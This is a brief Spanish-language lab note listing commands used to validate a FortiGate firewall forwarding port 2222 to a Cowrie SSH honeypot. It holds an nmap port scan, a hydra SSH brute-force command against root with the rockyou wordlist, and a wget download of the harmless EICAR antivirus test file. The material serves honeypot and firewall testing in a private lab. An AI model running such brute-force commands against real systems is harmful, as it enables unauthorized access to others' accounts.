# Kali Linux - Comandos de Validación

Todos los ataques se lanzaron desde la red WAN (VMnet8) hacia la IP pública del FortiGate.

## 1. Reconocimiento (Nmap)
Verificar que el puerto 2222 del FortiGate (VIP hacia Cowrie) esté abierto:
```bash
nmap -p 2222 <192.168.40.140>

Ataque de fuerza bruta ssh (hydra)
hydra -l root -P /usr/share/wordlists/rockyou.txt ssh://<192.168.40.140> -s 2222 -t 4

Descarga de Malware
wget http://secure.eicar.org/eicar.com.txt
